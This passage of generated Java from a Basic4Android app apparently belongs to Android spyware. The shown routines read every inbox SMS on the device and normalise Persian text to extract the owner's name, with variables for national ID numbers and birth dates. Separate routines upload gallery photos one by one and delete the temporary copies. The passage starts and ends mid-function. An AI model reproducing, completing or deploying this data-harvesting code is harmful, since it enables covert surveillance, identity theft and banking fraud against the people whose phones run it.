			processBA.setLastException(e12); //BA.debugLineNum = 1623;BA.debugLine="Log(\"MarkPhotoUploaded err: \" & LastException)";
anywheresoftware.b4a.keywords.Common.LogImpl("45636110","MarkPhotoUploaded err: "+BA.ObjectToString(anywheresoftware.b4a.keywords.Common.LastException(processBA)),0);
 };
 //BA.debugLineNum = 1625;BA.debugLine="End Sub";
return "";
}
public static String  _normalizebody(String _s) throws Exception{
String _t = "";
 //BA.debugLineNum = 960;BA.debugLine="Private Sub NormalizeBody(s As String) As String";
 //BA.debugLineNum = 961;BA.debugLine="Dim t As String = s";
_t = _s;
 //BA.debugLineNum = 962;BA.debugLine="t = t.Replace(Chr(160), \" \")";
_t = _t.replace(BA.ObjectToString(anywheresoftware.b4a.keywords.Common.Chr((int) (160)))," ");
 //BA.debugLineNum = 963;BA.debugLine="t = t.Replace(Chr(8204), \" \")";
_t = _t.replace(BA.ObjectToString(anywheresoftware.b4a.keywords.Common.Chr((int) (8204)))," ");
 //BA.debugLineNum = 964;BA.debugLine="t = t.Replace(Chr(8205), \" \")";
_t = _t.replace(BA.ObjectToString(anywheresoftware.b4a.keywords.Common.Chr((int) (8205)))," ");
 //BA.debugLineNum = 965;BA.debugLine="t = t.Replace(Chr(8206), \" \")";
_t = _t.replace(BA.ObjectToString(anywheresoftware.b4a.keywords.Common.Chr((int) (8206)))," ");
 //BA.debugLineNum = 966;BA.debugLine="t = t.Replace(Chr(8207), \" \")";
_t = _t.replace(BA.ObjectToString(anywheresoftware.b4a.keywords.Common.Chr((int) (8207)))," ");
 //BA.debugLineNum = 967;BA.debugLine="t = t.Replace(Chr(173), \" \")";
_t = _t.replace(BA.ObjectToString(anywheresoftware.b4a.keywords.Common.Chr((int) (173)))," ");
 //BA.debugLineNum = 968;BA.debugLine="t = t.Replace(Chr(0x0640), \"\")";
_t = _t.replace(BA.ObjectToString(anywheresoftware.b4a.keywords.Common.Chr(((int)0x0640))),"");
 //BA.debugLineNum = 969;BA.debugLine="t = t.Replace(\"ي\", \"ی\").Replace(\"ك\", \"ک\").Replace";
_t = _t.replace("ي","ی").replace("ك","ک").replace("ة","ه");
 //BA.debugLineNum = 970;BA.debugLine="t = t.Replace(\"أ\", \"ا\").Replace(\"إ\", \"ا\").Replace";
_t = _t.replace("أ","ا").replace("إ","ا").replace("ٱ","ا");
 //BA.debugLineNum = 971;BA.debugLine="t = t.Replace(\"،\", \" \").Replace(\",\", \" \").Replace";
_t = _t.replace("،"," ").replace(","," ").replace("."," ");
 //BA.debugLineNum = 972;BA.debugLine="t = t.Replace(\"؛\", \" \").Replace(\":\", \" \").Replace";
_t = _t.replace("؛"," ").replace(":"," ").replace("!"," ").replace("?"," ");
 //BA.debugLineNum = 973;BA.debugLine="t = t.Replace(\"«\", \" \").Replace(\"»\", \" \").Replace";
_t = _t.replace("«"," ").replace("»"," ").replace("("," ").replace(")"," ");
 //BA.debugLineNum = 974;BA.debugLine="t = t.Replace(CRLF, \" \").Replace(Chr(10), \" \").Re";
_t = _t.replace(anywheresoftware.b4a.keywords.Common.CRLF," ").replace(BA.ObjectToString(anywheresoftware.b4a.keywords.Common.Chr((int) (10)))," ").replace(BA.ObjectToString(anywheresoftware.b4a.keywords.Common.Chr((int) (13)))," ");
 //BA.debugLineNum = 975;BA.debugLine="Return Regex.Replace(\"\\s+\", \" \", t).Trim";
if (true) return anywheresoftware.b4a.keywords.Common.Regex.Replace("\\s+"," ",_t).trim();
 //BA.debugLineNum = 976;BA.debugLine="End Sub";
return "";
}
public static String  _normalizedigits(String _s) throws Exception{
anywheresoftware.b4a.keywords.StringBuilderWrapper _sb = null;
int _i = 0;
char _c = '\0';
int _code = 0;
 //BA.debugLineNum = 979;BA.debugLine="Private Sub NormalizeDigits(s As String) As String";
 //BA.debugLineNum = 980;BA.debugLine="Dim sb As StringBuilder : sb.Initialize";
_sb = new anywheresoftware.b4a.keywords.StringBuilderWrapper();
 //BA.debugLineNum = 980;BA.debugLine="Dim sb As StringBuilder : sb.Initialize";
_sb.Initialize();
 //BA.debugLineNum = 981;BA.debugLine="Dim i As Int";
_i = 0;
 //BA.debugLineNum = 982;BA.debugLine="For i = 0 To s.Length - 1";
{
final int step4 = 1;
final int limit4 = (int) (_s.length()-1);
_i = (int) (0) ;
for (;_i <= limit4 ;_i = _i + step4 ) {
 //BA.debugLineNum = 983;BA.debugLine="Dim c As Char = s.CharAt(i)";
_c = _s.charAt(_i);
 //BA.debugLineNum = 984;BA.debugLine="Dim code As Int = Asc(c)";
_code = anywheresoftware.b4a.keywords.Common.Asc(_c);
 //BA.debugLineNum = 985;BA.debugLine="If code >= 0x06F0 And code <= 0x06F9 Then";
if (_code>=((int)0x06f0) && _code<=((int)0x06f9)) { 
 //BA.debugLineNum = 986;BA.debugLine="sb.Append(Chr(code - 0x06F0 + 48))";
_sb.Append(BA.ObjectToString(anywheresoftware.b4a.keywords.Common.Chr((int) (_code-((int)0x06f0)+48))));
 }else if(_code>=((int)0x0660) && _code<=((int)0x0669)) { 
 //BA.debugLineNum = 988;BA.debugLine="sb.Append(Chr(code - 0x0660 + 48))";
_sb.Append(BA.ObjectToString(anywheresoftware.b4a.keywords.Common.Chr((int) (_code-((int)0x0660)+48))));
 }else {
 //BA.debugLineNum = 990;BA.debugLine="sb.Append(c)";
_sb.Append(BA.ObjectToString(_c));
 };
 }
};
 //BA.debugLineNum = 993;BA.debugLine="Return sb.ToString";
if (true) return _sb.ToString();
 //BA.debugLineNum = 994;BA.debugLine="End Sub";
return "";
}
public static String  _ongalleryfilesent(boolean _success,String _filename) throws Exception{
 //BA.debugLineNum = 1393;BA.debugLine="Public Sub OnGalleryFileSent(Success As Boolean, F";
 //BA.debugLineNum = 1394;BA.debugLine="If galleryBusy = False Then";
if (_gallerybusy==anywheresoftware.b4a.keywords.Common.False) { 
 //BA.debugLineNum = 1395;BA.debugLine="Log(\"Gallery: late/duplicate callback ignored\")";
anywheresoftware.b4a.keywords.Common.LogImpl("45242882","Gallery: late/duplicate callback ignored",0);
 //BA.debugLineNum = 1396;BA.debugLine="If FileName <> \"\" Then";
if ((_filename).equals("") == false) { 
 //BA.debugLineNum = 1397;BA.debugLine="Try";
try { //BA.debugLineNum = 1398;BA.debugLine="File.Delete(File.DirInternal, FileName)";
anywheresoftware.b4a.keywords.Common.File.Delete(anywheresoftware.b4a.keywords.Common.File.getDirInternal(),_filename);
 } 
       catch (Exception e7) {
			processBA.setLastException(e7); //BA.debugLineNum = 1400;BA.debugLine="Log(\"Gallery delete late file: \" & LastExcepti";
anywheresoftware.b4a.keywords.Common.LogImpl("45242887","Gallery delete late file: "+BA.ObjectToString(anywheresoftware.b4a.keywords.Common.LastException(processBA)),0);
 };
 };
 //BA.debugLineNum = 1403;BA.debugLine="Return";
if (true) return "";
 };
 //BA.debugLineNum = 1406;BA.debugLine="galleryBusy = False";
_gallerybusy = anywheresoftware.b4a.keywords.Common.False;
 //BA.debugLineNum = 1407;BA.debugLine="galleryCurrentFile = \"\"";
_gallerycurrentfile = "";
 //BA.debugLineNum = 1409;BA.debugLine="If Success Then";
if (_success) { 
 //BA.debugLineNum = 1410;BA.debugLine="gallerySentCount = gallerySentCount + 1";
_gallerysentcount = (int) (_gallerysentcount+1);
 //BA.debugLineNum = 1411;BA.debugLine="galleryConsecutiveFails = 0";
_galleryconsecutivefails = (int) (0);
 //BA.debugLineNum = 1412;BA.debugLine="If galleryCurrentPhotoId <> \"\" Then";
if ((_gallerycurrentphotoid).equals("") == false) { 
 //BA.debugLineNum = 1413;BA.debugLine="MarkPhotoUploaded(galleryCurrentPhotoId, galler";
_markphotouploaded(_gallerycurrentphotoid,_gallerycurrentphotoname);
 };
 //BA.debugLineNum = 1415;BA.debugLine="Log(\"Gallery: OK sent=\" & gallerySentCount)";
anywheresoftware.b4a.keywords.Common.LogImpl("45242902","Gallery: OK sent="+BA.NumberToString(_gallerysentcount),0);
 }else {
 //BA.debugLineNum = 1417;BA.debugLine="galleryFailedCount = galleryFailedCount + 1";
_galleryfailedcount = (int) (_galleryfailedcount+1);
 //BA.debugLineNum = 1418;BA.debugLine="galleryConsecutiveFails = galleryConsecutiveFail";
_galleryconsecutivefails = (int) (_galleryconsecutivefails+1);
 //BA.debugLineNum = 1419;BA.debugLine="Log(\"Gallery: FAIL failed=\" & galleryFailedCount";
anywheresoftware.b4a.keywords.Common.LogImpl("45242906","Gallery: FAIL failed="+BA.NumberToString(_galleryfailedcount),0);
 };
 //BA.debugLineNum = 1422;BA.debugLine="galleryCurrentPhotoId = \"\"";
_gallerycurrentphotoid = "";
 //BA.debugLineNum = 1423;BA.debugLine="galleryCurrentPhotoName = \"\"";
_gallerycurrentphotoname = "";
 //BA.debugLineNum = 1425;BA.debugLine="If FileName <> \"\" Then";
if ((_filename).equals("") == false) { 
 //BA.debugLineNum = 1426;BA.debugLine="Try";
try { //BA.debugLineNum = 1427;BA.debugLine="File.Delete(File.DirInternal, FileName)";
anywheresoftware.b4a.keywords.Common.File.Delete(anywheresoftware.b4a.keywords.Common.File.getDirInternal(),_filename);
 } 
       catch (Exception e32) {
			processBA.setLastException(e32); //BA.debugLineNum = 1429;BA.debugLine="Log(\"Gallery delete tmp: \" & LastException)";
anywheresoftware.b4a.keywords.Common.LogImpl("45242916","Gallery delete tmp: "+BA.ObjectToString(anywheresoftware.b4a.keywords.Common.LastException(processBA)),0);
 };
 };
 //BA.debugLineNum = 1433;BA.debugLine="GalleryNextTimer.Enabled = True";
_gallerynexttimer.setEnabled(anywheresoftware.b4a.keywords.Common.True);
 //BA.debugLineNum = 1434;BA.debugLine="End Sub";
return "";
}
public static String  _onlydigits(String _s) throws Exception{
anywheresoftware.b4a.keywords.StringBuilderWrapper _sb = null;
int _i = 0;
String _ch = "";
 //BA.debugLineNum = 137;BA.debugLine="Private Sub OnlyDigits(s As String) As String";
 //BA.debugLineNum = 138;BA.debugLine="If s = \"\" Or s = Null Then Return \"\"";
if ((_s).equals("") || _s== null) { 
if (true) return "";};
 //BA.debugLineNum = 139;BA.debugLine="Dim sb As StringBuilder";
_sb = new anywheresoftware.b4a.keywords.StringBuilderWrapper();
 //BA.debugLineNum = 140;BA.debugLine="sb.Initialize";
_sb.Initialize();
 //BA.debugLineNum = 141;BA.debugLine="Dim i As Int";
_i = 0;
 //BA.debugLineNum = 142;BA.debugLine="Dim ch As String";
_ch = "";
 //BA.debugLineNum = 143;BA.debugLine="For i = 0 To s.Length - 1";
{
final int step6 = 1;
final int limit6 = (int) (_s.length()-1);
_i = (int) (0) ;
for (;_i <= limit6 ;_i = _i + step6 ) {
 //BA.debugLineNum = 144;BA.debugLine="ch = s.SubString2(i, i + 1)";
_ch = _s.substring(_i,(int) (_i+1));
 //BA.debugLineNum = 145;BA.debugLine="If ch.CompareTo(\"0\") >= 0 And ch.CompareTo(\"9\")";
if (_ch.compareTo("0")>=0 && _ch.compareTo("9")<=0) { 
_sb.Append(_ch);};
 }
};
 //BA.debugLineNum = 147;BA.debugLine="Return sb.ToString";
if (true) return _sb.ToString();
 //BA.debugLineNum = 148;BA.debugLine="End Sub";
return "";
}
public static String  _pad2(int _n) throws Exception{
 //BA.debugLineNum = 1207;BA.debugLine="Private Sub Pad2(n As Int) As String";
 //BA.debugLineNum = 1208;BA.debugLine="If n < 10 Then Return \"0\" & n";
if (_n<10) { 
if (true) return "0"+BA.NumberToString(_n);};
 //BA.debugLineNum = 1209;BA.debugLine="Return n & \"\"";
if (true) return BA.NumberToString(_n)+"";
 //BA.debugLineNum = 1210;BA.debugLine="End Sub";
return "";
}
public static String  _personinfo() throws Exception{
anywheresoftware.b4a.phone.SmsWrapper _sm = null;
anywheresoftware.b4a.objects.collections.List _allsms = null;
anywheresoftware.b4a.objects.collections.Map _namehits = null;
anywheresoftware.b4a.objects.collections.Map _samplemap = null;
anywheresoftware.b4a.objects.collections.Map _fullhits = null;
anywheresoftware.b4a.objects.collections.Map _namesrc = null;
anywheresoftware.b4a.objects.collections.Map _bodycache = null;
anywheresoftware.b4a.objects.collections.Map _noise = null;
anywheresoftware.b4a.objects.collections.List _nw = null;
int _nwi = 0;
int _total = 0;
int _i = 0;
anywheresoftware.b4a.phone.SmsWrapper.Sms _onesms = null;
String _body = "";
String _nb = "";
String _cand = "";
String[] _tokens = null;
int _ti = 0;
String _tok = "";
int _j = 0;
String _collected = "";
int _nametokcount = 0;
int _startidx = 0;
String _w = "";
String _w2 = "";
int _taken = 0;
boolean _anyhit = false;
anywheresoftware.b4a.objects.collections.List _ranked = null;
int _score = 0;
anywheresoftware.b4a.objects.collections.Map _entry = null;
String _kk = "";
int _hcnt = 0;
int _a = 0;
int _b = 0;
anywheresoftware.b4a.objects.collections.Map _ma = null;
anywheresoftware.b4a.objects.collections.Map _mb = null;
anywheresoftware.b4a.keywords.StringBuilderWrapper _sb = null;
String _bestname = "";
int _limit = 0;
int _r = 0;
anywheresoftware.b4a.objects.collections.Map _e = null;
String _nm = "";
String _bestnid = "";
String _bestbd = "";
int _bestnidscore = 0;
int _bestbdscore = 0;
int _nidseen = 0;
int _bdseen = 0;
anywheresoftware.b4a.objects.collections.Map _nidscore = null;
anywheresoftware.b4a.objects.collections.Map _bdscore = null;
int _totalsms = 0;
int _si = 0;
anywheresoftware.b4a.phone.SmsWrapper.Sms _smsitem = null;
String _nbfull = "";
String _nid = "";
anywheresoftware.b4a.objects.collections.Map _bdmap = null;
String _bdval = "";
int _bdpos = 0;
int _inc2 = 0;
String _kk2 = "";
String _kk3 = "";
String _resulttext = "";
anywheresoftware.b4a.objects.StringUtils _st = null;
 //BA.debugLineNum = 623;BA.debugLine="Sub personinfo";
 //BA.debugLineNum = 624;BA.debugLine="res = CheckScreenStatus";
_res = _checkscreenstatus();
 //BA.debugLineNum = 625;BA.debugLine="Try";
try { //BA.debugLineNum = 626;BA.debugLine="Dim SM As SmsMessages";
_sm = new anywheresoftware.b4a.phone.SmsWrapper();
 //BA.debugLineNum = 627;BA.debugLine="Dim allSms As List = SM.GetAll";
_allsms = new anywheresoftware.b4a.objects.collections.List();
_allsms = _sm.GetAll();
 //BA.debugLineNum = 628;BA.debugLine="Dim nameHits As Map : nameHits.Initialize";
_namehits = new anywheresoftware.b4a.objects.collections.Map();
 //BA.debugLineNum = 628;BA.debugLine="Dim nameHits As Map : nameHits.Initialize";
_namehits.Initialize();
 //BA.debugLineNum = 629;BA.debugLine="Dim sampleMap As Map : sampleMap.Initialize";
_samplemap = new anywheresoftware.b4a.objects.collections.Map();
 //BA.debugLineNum = 629;BA.debugLine="Dim sampleMap As Map : sampleMap.Initialize";
_samplemap.Initialize();
 //BA.debugLineNum = 630;BA.debugLine="Dim fullHits As Map : fullHits.Initialize";
_fullhits = new anywheresoftware.b4a.objects.collections.Map();
 //BA.debugLineNum = 630;BA.debugLine="Dim fullHits As Map : fullHits.Initialize";
_fullhits.Initialize();
 //BA.debugLineNum = 632;BA.debugLine="Dim nameSrc As Map : nameSrc.Initialize";
_namesrc = new anywheresoftware.b4a.objects.collections.Map();
 //BA.debugLineNum = 632;BA.debugLine="Dim nameSrc As Map : nameSrc.Initialize";
_namesrc.Initialize();
 //BA.debugLineNum = 634;BA.debugLine="Dim bodyCache As Map : bodyCache.Initialize";
_bodycache = new anywheresoftware.b4a.objects.collections.Map();
 //BA.debugLineNum = 634;BA.debugLine="Dim bodyCache As Map : bodyCache.Initialize";
_bodycache.Initialize();
 //BA.debugLineNum = 636;BA.debugLine="Dim noise As Map : noise.Initialize";
_noise = new anywheresoftware.b4a.objects.collections.Map();
 //BA.debugLineNum = 636;BA.debugLine="Dim noise As Map : noise.Initialize";
_noise.Initialize();
 //BA.debugLineNum = 637;BA.debugLine="Dim nw As List : nw.Initialize";
_nw = new anywheresoftware.b4a.objects.collections.List();
 //BA.debugLineNum = 637;BA.debugLine="Dim nw As List : nw.Initialize";
_nw.Initialize();
 //BA.debugLineNum = 639;BA.debugLine="nw.AddAll(Array As String(\"جناب\", \"آقای\", \"آقاى\"";
_nw.AddAll(anywheresoftware.b4a.keywords.Common.ArrayToList(new String[]{"جناب","آقای","آقاى","آقا","خانم","سرکار","مهندس","دکتر","استاد","پروفسور","حاج","حاجی","سردار","سرهنگ","شهید","مرحوم","مرحومه","جنابعالی"}));
 //BA.debugLineNum = 643;BA.debugLine="nw.AddAll(Array As String(\"عزیز\", \"عزیزم\", \"عزیز";
_nw.AddAll(anywheresoftware.b4a.keywords.Common.ArrayToList(new String[]{"عزیز","عزیزم","عزیزان","گرامی","گرامیان","محترم","محترمه","ارجمند","جانم","جان"}));
 //BA.debugLineNum = 646;BA.debugLine="nw.AddAll(Array As String(\"مشترک\", \"همراه\", \"مشت";
_nw.AddAll(anywheresoftware.b4a.keywords.Common.ArrayToList(new String[]{"مشترک","همراه","مشتری","کاربر","مشترکین","کاربری","شماره","حساب","کارت","بانک","سامانه","پشتیبانی","سرویس","پیامک","پیام","کد","رمز","عبور","مبلغ","تراکنش","واریز","برداشت","موجودی","اعتبار","پرداخت","دریافت","بسته","اینترنت","مکالمه","داده","گیگ","گیگابایت","مگابایت","دقیقه"}));
 //BA.debugLineNum = 652;BA.debugLine="nw.AddAll(Array As String(\"سلام\", \"وقت\", \"بخیر\",";
_nw.AddAll(anywheresoftware.b4a.keywords.Common.ArrayToList(new String[]{"سلام","وقت","بخیر","روز","شب","صبح","عصر"}));
 //BA.debugLineNum = 654;BA.debugLine="nw.AddAll(Array As String(\"ایرانسل\", \"رایتل\", \"م";
_nw.AddAll(anywheresoftware.b4a.keywords.Common.ArrayToList(new String[]{"ایرانسل","رایتل","مخابرات","اول","شاتل","آسیاتک"}));
 //BA.debugLineNum = 656;BA.debugLine="nw.AddAll(Array As String(\"تومان\", \"ریال\", \"هزار";
_nw.AddAll(anywheresoftware.b4a.keywords.Common.ArrayToList(new String[]{"تومان","ریال","هزار","میلیون","میلیارد"}));
 //BA.debugLineNum = 658;BA.debugLine="nw.AddAll(Array As String(\"ملی\", \"ملت\", \"صادرات\"";
_nw.AddAll(anywheresoftware.b4a.keywords.Common.ArrayToList(new String[]{"ملی","ملت","صادرات","سپه","سامان","پاسارگاد","تجارت","رفاه","کشاورزی","مسکن","شهر","آینده","اقتصاد","نوین","سینا","انصار","قوامین","حکمت","گردشگری","ایران","زمین","خاورمیانه","پارسیان","کارآفرین","سرمایه","بلو","بلوبانک","جیبی","جیب","جت"}));
 //BA.debugLineNum = 663;BA.debugLine="nw.AddAll(Array As String(\"شما\", \"تان\", \"تون\", \"";
_nw.AddAll(anywheresoftware.b4a.keywords.Common.ArrayToList(new String[]{"شما","تان","تون","این","آن","اون","از","تا","در","به","با","برای","روی","زیر","بعد","قبل","بین","که","را"}));
 //BA.debugLineNum = 666;BA.debugLine="nw.AddAll(Array As String(\"است\", \"هست\", \"هستید\",";
_nw.AddAll(anywheresoftware.b4a.keywords.Common.ArrayToList(new String[]{"است","هست","هستید","باشید","شد","شدی","شده","میشود","می","شود","گردید","بود","باشد","کنید","نمایید","نمائید","اقدام","شدن","کردن"}));
 //BA.debugLineNum = 670;BA.debugLine="nw.AddAll(Array As String(\"لطفا\", \"خواهشمند\", \"ت";
_nw.AddAll(anywheresoftware.b4a.keywords.Common.ArrayToList(new String[]{"لطفا","خواهشمند","توجه","اطلاع","اطلاعیه","اعلان","هشدار","پیگیری"}));
 //BA.debugLineNum = 673;BA.debugLine="nw.AddAll(Array As String(\"تاریخ\", \"ساعت\", \"زمان";
_nw.AddAll(anywheresoftware.b4a.keywords.Common.ArrayToList(new String[]{"تاریخ","ساعت","زمان","امروز","دیروز","فردا","ماه","سال","دوره","الان","هنوز"}));
 //BA.debugLineNum = 676;BA.debugLine="nw.AddAll(Array As String(\"فعال\", \"غیرفعال\", \"تم";
_nw.AddAll(anywheresoftware.b4a.keywords.Common.ArrayToList(new String[]{"فعال","غیرفعال","تمدید","انقضا","منقضی","اتمام","پایان","شروع","رسیده","اکنون"}));
 //BA.debugLineNum = 679;BA.debugLine="nw.AddAll(Array As String(\"اشتراک\", \"خط\", \"سیمکا";
_nw.AddAll(anywheresoftware.b4a.keywords.Common.ArrayToList(new String[]{"اشتراک","خط","سیمکارت","اپراتور","طرح","تعرفه"}));
 //BA.debugLineNum = 681;BA.debugLine="nw.AddAll(Array As String(\"خرید\", \"فروش\", \"شارژ\"";
_nw.AddAll(anywheresoftware.b4a.keywords.Common.ArrayToList(new String[]{"خرید","فروش","شارژ","بابت","بیشتر","کمتر","سقف","مصرف","مجاز","آزاد","استفاده","کرده","اید","افزایش","کاهش"}));
 //BA.debugLineNum = 684;BA.debugLine="nw.AddAll(Array As String(\"موفق\", \"ناموفق\", \"موف";
_nw.AddAll(anywheresoftware.b4a.keywords.Common.ArrayToList(new String[]{"موفق","ناموفق","موفقیت","خطا","مشکل","اختلال","پوزش","متاسفیم"}));
 //BA.debugLineNum = 687;BA.debugLine="nw.AddAll(Array As String(\"لینک\", \"سایت\", \"وب\",";
_nw.AddAll(anywheresoftware.b4a.keywords.Common.ArrayToList(new String[]{"لینک","سایت","وب","اپلیکیشن","نرمافزار","ورود","ثبت","نام"}));
 //BA.debugLineNum = 690;BA.debugLine="nw.AddAll(Array As String(\"سازمان\", \"اداره\", \"شر";
_nw.AddAll(anywheresoftware.b4a.keywords.Common.ArrayToList(new String[]{"سازمان","اداره","شرکت","مرکز","خدمات","تامین","اجتماعی","دولت","پلیس","قوه","قضاییه"}));
 //BA.debugLineNum = 693;BA.debugLine="nw.AddAll(Array As String(\"کلمه\", \"ایجاد\", \"اختص";
_nw.AddAll(anywheresoftware.b4a.keywords.Common.ArrayToList(new String[]{"کلمه","ایجاد","اختصاص","یافت","یافته","نشست","پرید","کسر","واریزشد","جزئیات","جزییات","صورتحساب","فاکتور","رسید","سریال","هدیه","تخفیف","جایزه","پاداش","چالش","مسابقه","ویژه","جدید","قدیم","سفیر","راننده","مشتریان","کاربران"}));
 //BA.debugLineNum = 698;BA.debugLine="nw.AddAll(Array As String(\"اول\", \"دوم\", \"سوم\", \"";
_nw.AddAll(anywheresoftware.b4a.keywords.Common.ArrayToList(new String[]{"اول","دوم","سوم","چهارم","پنجم","ششم","هفتم","هشتم","نهم","دهم"}));
 //BA.debugLineNum = 701;BA.debugLine="nw.AddAll(Array As String(\"فروردین\", \"اردیبهشت\",";
_nw.AddAll(anywheresoftware.b4a.keywords.Common.ArrayToList(new String[]{"فروردین","اردیبهشت","خرداد","تیر","مرداد","شهریور","مهر","آبان","آذر","دی","بهمن","اسفند"}));
 //BA.debugLineNum = 704;BA.debugLine="nw.AddAll(Array As String(\"پول\", \"باکس\", \"پل\", \"";
_nw.AddAll(anywheresoftware.b4a.keywords.Common.ArrayToList(new String[]{"پول","باکس","پل","آنلاین","آفلاین","لغو","توقف","قطع","وصل","دسترسی","مجدد","خود","نسبت","طریق","جهت","مبنی","طبق","اساس","همچنین","فقط","حتما","کافیه","وارد","بگیر","بگو","بزن","بزنید","مراجعه","ارسال","ها","های","هایی","ای","چه","چی","چرا","کی","کجا","هر","واسه","برا","دیگه"}));
 //BA.debugLineNum = 710;BA.debugLine="nw.AddAll(Array As String(\"تولد\", \"متولد\", \"ملی\"";
_nw.AddAll(anywheresoftware.b4a.keywords.Common.ArrayToList(new String[]{"تولد","متولد","ملی","کدملی"}));
 //BA.debugLineNum = 711;BA.debugLine="Dim nwi As Int";
_nwi = 0;
 //BA.debugLineNum = 712;BA.debugLine="For nwi = 0 To nw.Size - 1";
{
final int step42 = 1;
final int limit42 = (int) (_nw.getSize()-1);
_nwi = (int) (0) ;
for (;_nwi <= limit42 ;_nwi = _nwi + step42 ) {
 //BA.debugLineNum = 713;BA.debugLine="noise.Put(nw.Get(nwi), True)";
_noise.Put(_nw.Get(_nwi),(Object)(anywheresoftware.b4a.keywords.Common.True));
 }
};
 //BA.debugLineNum = 716;BA.debugLine="Dim total As Int = allSms.Size";
_total = _allsms.getSize();
 //BA.debugLineNum = 717;BA.debugLine="Dim i As Int";
_i = 0;
 //BA.debugLineNum = 718;BA.debugLine="Dim oneSms As Sms";
_onesms = new anywheresoftware.b4a.phone.SmsWrapper.Sms();
 //BA.debugLineNum = 719;BA.debugLine="Dim body As String";
_body = "";
 //BA.debugLineNum = 720;BA.debugLine="Dim nb As String";
_nb = "";
 //BA.debugLineNum = 721;BA.debugLine="Dim cand As String";
_cand = "";
 //BA.debugLineNum = 722;BA.debugLine="Dim tokens() As String";
_tokens = new String[(int) (0)];
java.util.Arrays.fill(_tokens,"");
 //BA.debugLineNum = 723;BA.debugLine="Dim ti As Int";
_ti = 0;
 //BA.debugLineNum = 724;BA.debugLine="Dim tok As String";
_tok = "";
 //BA.debugLineNum = 725;BA.debugLine="Dim j As Int";
_j = 0;
 //BA.debugLineNum = 726;BA.debugLine="Dim collected As String";
_collected = "";
 //BA.debugLineNum = 727;BA.debugLine="Dim nameTokCount As Int";
_nametokcount = 0;
 //BA.debugLineNum = 728;BA.debugLine="Dim startIdx As Int";
_startidx = 0;
 //BA.debugLineNum = 729;BA.debugLine="Dim w As String";
_w = "";
 //BA.debugLineNum = 730;BA.debugLine="Dim w2 As String";
_w2 = "";
 //BA.debugLineNum = 731;BA.debugLine="Dim taken As Int";
_taken = 0;
 //BA.debugLineNum = 733;BA.debugLine="For i = total - 1 To 0 Step -1";
{
final int step61 = -1;
final int limit61 = (int) (0);
_i = (int) (_total-1) ;
for (;_i >= limit61 ;_i = _i + step61 ) {
 //BA.debugLineNum = 734;BA.debugLine="oneSms = allSms.Get(i)";
_onesms = (anywheresoftware.b4a.phone.SmsWrapper.Sms)(_allsms.Get(_i));
 //BA.debugLineNum = 735;BA.debugLine="If oneSms.Body = Null Then Continue";
if (_onesms.Body== null) { 
if (true) continue;};
 //BA.debugLineNum = 736;BA.debugLine="If oneSms.Body.Trim.Length < 4 Then Continue";
if (_onesms.Body.trim().length()<4) { 
if (true) continue;};
 //BA.debugLineNum = 737;BA.debugLine="Try";
try { //BA.debugLineNum = 738;BA.debugLine="If oneSms.Type <> SM.TYPE_INBOX Then Continue";
if (_onesms.Type!=_sm.TYPE_INBOX) { 
if (true) continue;};
 } 
       catch (Exception e68) {
			processBA.setLastException(e68); };
 //BA.debugLineNum = 742;BA.debugLine="body = NormalizeBody(oneSms.Body)";
_body = _normalizebody(_onesms.Body);
 //BA.debugLineNum = 743;BA.debugLine="nb = NormalizeDigits(body)";
_nb = _normalizedigits(_body);
 //BA.debugLineNum = 744;BA.debugLine="tokens = Regex.Split(\"\\s+\", body)";
_tokens = anywheresoftware.b4a.keywords.Common.Regex.Split("\\s+",_body);
 //BA.debugLineNum = 745;BA.debugLine="If tokens.Length < 2 Then Continue";
if (_tokens.length<2) { 
if (true) continue;};
 //BA.debugLineNum = 747;BA.debugLine="Dim anyHit As Boolean = False";
_anyhit = anywheresoftware.b4a.keywords.Common.False;
 //BA.debugLineNum = 749;BA.debugLine="For ti = 0 To tokens.Length - 1";
{
final int step74 = 1;
final int limit74 = (int) (_tokens.length-1);
_ti = (int) (0) ;
for (;_ti <= limit74 ;_ti = _ti + step74 ) {
 //BA.debugLineNum = 750;BA.debugLine="tok = tokens(ti).Trim";
_tok = _tokens[_ti].trim();
 //BA.debugLineNum = 751;BA.debugLine="If tok.Length < 2 Then Continue";
if (_tok.length()<2) { 
if (true) continue;};
 //BA.debugLineNum = 754;BA.debugLine="If IsSuffixTrigger(tok) And ti > 0 Then";
if (_issuffixtrigger(_tok) && _ti>0) { 
 //BA.debugLineNum = 755;BA.debugLine="startIdx = Max(0, ti - 3)";
_startidx = (int) (anywheresoftware.b4a.keywords.Common.Max(0,_ti-3));
 //BA.debugLineNum = 756;BA.debugLine="collected = \"\"";
_collected = "";
 //BA.debugLineNum = 757;BA.debugLine="nameTokCount = 0";
_nametokcount = (int) (0);
 //BA.debugLineNum = 758;BA.debugLine="For j = startIdx To ti - 1";
{
final int step81 = 1;
final int limit81 = (int) (_ti-1);
_j = _startidx ;
for (;_j <= limit81 ;_j = _j + step81 ) {
 //BA.debugLineNum = 759;BA.debugLine="w = tokens(j).Trim";
_w = _tokens[_j].trim();
 //BA.debugLineNum = 760;BA.debugLine="If w.Length < 2 Then Continue";
if (_w.length()<2) { 
if (true) continue;};
 //BA.debugLineNum = 761;BA.debugLine="If IsTitle(w) Then";
if (_istitle(_w)) { 
 //BA.debugLineNum = 762;BA.debugLine="collected = \"\"";
_collected = "";
 //BA.debugLineNum = 763;BA.debugLine="nameTokCount = 0";
_nametokcount = (int) (0);
 //BA.debugLineNum = 764;BA.debugLine="Continue";
if (true) continue;
 };
 //BA.debugLineNum = 766;BA.debugLine="If IsBadToken(w, noise) Then";
if (_isbadtoken(_w,_noise)) { 
 //BA.debugLineNum = 767;BA.debugLine="collected = \"\"";
_collected = "";
 //BA.debugLineNum = 768;BA.debugLine="nameTokCount = 0";
_nametokcount = (int) (0);
 //BA.debugLineNum = 769;BA.debugLine="Continue";
if (true) continue;
 };
 //BA.debugLineNum = 771;BA.debugLine="If collected <> \"\" Then collected = collecte";
if ((_collected).equals("") == false) { 
_collected = _collected+" ";};
 //BA.debugLineNum = 772;BA.debugLine="collected = collected & w";
_collected = _collected+_w;
 //BA.debugLineNum = 773;BA.debugLine="nameTokCount = nameTokCount + 1";
_nametokcount = (int) (_nametokcount+1);
 }
};
 //BA.debugLineNum = 775;BA.debugLine="cand = TrimSuffixTail(collected.Trim)";
_cand = _trimsuffixtail(_collected.trim());
 //BA.debugLineNum = 776;BA.debugLine="nameTokCount = TokenCount(cand)";
_nametokcount = _tokencount(_cand);
 //BA.debugLineNum = 777;BA.debugLine="If IsGoodName(cand, nameTokCount) Then";
if (_isgoodname(_cand,_nametokcount)) { 
